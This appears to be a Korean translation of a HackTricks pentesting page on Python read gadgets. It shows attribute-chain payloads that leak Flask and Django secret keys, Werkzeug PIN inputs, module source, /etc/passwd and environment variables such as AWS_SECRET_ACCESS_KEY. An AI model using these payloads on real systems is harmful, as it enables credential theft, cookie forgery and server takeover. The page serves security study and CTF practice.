# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Python 내부 데이터 읽기 가젯

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

[**Python 포맷 문자열**](bypass-python-sandboxes/index.html#python-format-string)이나 [**클래스 오염**](class-pollution-pythons-prototype-pollution.md) 같은 다양한 취약점을 이용하면 **Python 내부 데이터를 읽을 수는 있지만 코드를 실행할 수는 없을** 수 있습니다. 따라서 모의 침투 테스터는 이러한 읽기 권한을 최대한 활용해 **민감한 권한 정보를 얻고 취약점의 영향을 확대**해야 합니다.

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask - 비밀 키 읽기

Flask 애플리케이션의 기본 페이지에는 이 **비밀 키가 설정된** **`app`** 전역 객체가 있을 수 있습니다.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

이 경우 [**Python 샌드박스 우회 페이지**](bypass-python-sandboxes/index.html)에 나온 전역 객체에 **접근하는** 가젯을 사용하면 이 객체에 접근할 수 있습니다.

**취약점이 다른 Python 파일에 있는** 경우에는 파일을 탐색해 메인 파일에 도달하고 전역 객체 **`app.secret_key`** 에 접근할 가젯이 필요합니다. 이 키를 알고 있으면 [**권한을 상승**할 수도 있습니다](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

[이 글에서 가져온](https://ctftime.org/writeup/36082) 다음과 같은 페이로드를 사용합니다:<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

이 페이로드를 사용해 **`app.secret_key`를 읽으세요**. 원래 버그를 통해 쓰기 기능도 사용할 수 있다면(예: 클래스 오염), 같은 경로로 키를 교체하고 더 높은 권한의 Flask 쿠키에 서명할 수 있습니다.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug - machine_id 및 노드 uuid

[**이 글의 페이로드를 사용하면**](https://vozec.fr/writeups/tweedle-dum-dee/) **machine_id**와 **uuid** 노드에 접근할 수 있습니다. 이 값들은 [**Werkzeug pin을 생성**](../../network-services-pentesting/pentesting-web/werkzeug.md)하고 **디버그 모드가 활성화된** 경우 Python 콘솔 `/console`에 접근하는 데 필요한 **비공개 정보**입니다:<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> 웹 페이지에서 **오류**를 발생시키면 서버의 **`app.py` 로컬 경로**를 확인할 수 있으며, 이를 통해 **경로를 알아낼 수 있습니다**.

취약점이 다른 Python 파일에 있다면, 메인 Python 파일의 객체에 접근하는 앞의 Flask 기법을 참고하세요.

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django - SECRET_KEY 및 설정 모듈

애플리케이션이 시작되면 Django 설정 객체는 `sys.modules`에 캐시됩니다. 읽기 기능만 있어도 **`SECRET_KEY`**, 대체 키, 데이터베이스 자격 증명 또는 서명 솔트를 유출할 수 있습니다:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

취약한 가젯이 다른 모듈에 있다면 먼저 전역 변수부터 탐색하세요:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS`는 현재 `SECRET_KEY`만큼이나 중요합니다. 키 교체 중에도 이전 서명 값을 검증하는 데 계속 사용되기 때문입니다.<sup>[[1]](#references)</sup> 또한 `SESSION_ENGINE`과 `SESSION_SERIALIZER`도 유출하면 영향이 쿠키 위조에 그치는지, 아니면 더 심각한지 빠르게 판단할 수 있습니다. 웹에 미치는 영향에 대한 자세한 내용은 [**Django 모의 침투 페이지**](../../network-services-pentesting/pentesting-web/django.md)를 확인하세요.

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>모듈 로더 가젯 - 소스 코드 및 파일 읽기

로드된 Python 모듈에는 대개 `__loader__`가 있습니다. 파일 기반 로더는 흔히 `get_source()`와 `get_data()`를 제공하므로, 모듈 객체에는 접근할 수 있지만 `open()`은 사용할 수 없을 때 유용한 **읽기 전용 기능**이 됩니다:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

이는 **설정 모듈, 블루프린트, 헬퍼 파일 또는 숨겨진 경로**를 덤프하고 API 키, DSN, 플래그 경로 또는 추가 가젯 진입점을 찾아내는 데 매우 유용합니다.

서브클래스 열거만 할 수 있다면 인덱스를 하드코딩하는 대신 이름으로 로더를 검색하세요:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>제너레이터 / 코루틴 프레임 전역 변수

제너레이터/코루틴 객체를 만들거나 이에 접근할 수 있다면, 해당 프레임에서 전역 변수를 유출할 수 있습니다. **함수 `__globals__` 가젯 없이도**. 더블 언더스코어 이름만 차단하고 `gi_frame`, `ag_frame`, `cr_frame` 또는 `f_globals` 같은 프레임 속성을 간과하는 필터를 우회하는 데 유용합니다:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

프레임 전역 변수에 접근한 뒤에는 다른 가젯과 똑같이 진행하면 됩니다(`sys.modules`, 설정 객체, `os.environ` 등). 최근 샌드박스 탈출 사례에서 이 방법이 계속 재발견되는 이유는 `gi_frame`과 `f_globals`가 더블 언더스코어 속성이 아니며, 단순한 차단 목록을 통과하는 경우가 많기 때문입니다.

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>로드된 모듈을 통한 환경 변수 / 클라우드 자격 증명

많은 격리 환경은 여전히 어딘가에서 `os` 또는 `sys`를 임포트합니다. 접근 가능한 함수의 `__init__.__globals__`를 악용해 이미 임포트된 `os` 모듈로 이동한 다음 API 토큰, 클라우드 키 또는 플래그가 들어 있는 **환경 변수**를 덤프할 수 있습니다:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

서브클래스 인덱스가 필터링된다면 로더를 사용하세요:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

환경 변수는 읽기 권한만으로 시작해 시스템을 완전히 장악하는 데 필요한 유일한 비밀 정보인 경우가 많습니다(클라우드 IAM 키, 데이터베이스 URL, 서명 키 등).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Django-Unicorn 클래스 오염 (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), 영향받는 버전`<0.61.0`)에서는 조작된 컴포넌트 요청을 통해 **클래스 오염**이 가능했습니다. `__init__.__globals__` 같은 속성 경로를 이용하면 컴포넌트 모듈의 전역 변수와 임포트된 모듈에 접근할 수 있었습니다. 권고문에서는 읽기 전용 공격이 아니라 Django의 `SECRET_KEY`와 `os.environ`의 값을 덮어쓰는 방법을 보여 줍니다. 읽기 전용 익스플로잇이 아니라는 점입니다.<sup>[[5]](#references)</sup> 별도의 버그로 동일한 객체 그래프에 대한 읽기 권한을 얻을 수 있다면, 해당 전역 변수에서 코드 실행 없이도 설정과 자격 증명이 노출될 수 있습니다.

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>연쇄 공격용 가젯 모음

최근 CTF와 pyjail 연구에서는 속성 접근과 서브클래스 열거만으로 구성한 신뢰할 수 있는 읽기 체인이 소개되고 있습니다. 커뮤니티에서 관리하는 [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker) 같은 목록에는 객체에서 `__globals__`로 이동할 수 있도록 조합 가능한 수백 개의 최소 가젯이 정리되어 있으며, `sys.modules`를 거쳐 마침내 민감한 데이터에 접근할 수 있습니다.<sup>[[2]](#references)</sup> 원시 서브클래스 인덱스보다 **속성/이름 기반 검색**을 우선하세요. `os._wrap_close`, `FileLoader`, `warnings.catch_warnings` 등의 위치는 Python 버전과 추가로 임포트된 라이브러리에 따라 달라지기 때문입니다. 이러한 위치는 Python 버전과 추가로 임포트된 라이브러리에 따라 달라집니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Django 암호화 서명 문서](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – Python 샌드박스 가젯 위키](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / 작업 관리자 / 풀이](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – FCSC 2023 풀이](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [원격 코드 실행, XSS, 서비스 거부 및 인증 우회로 이어지는 Django-Unicorn 클래스 오염 취약점 (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
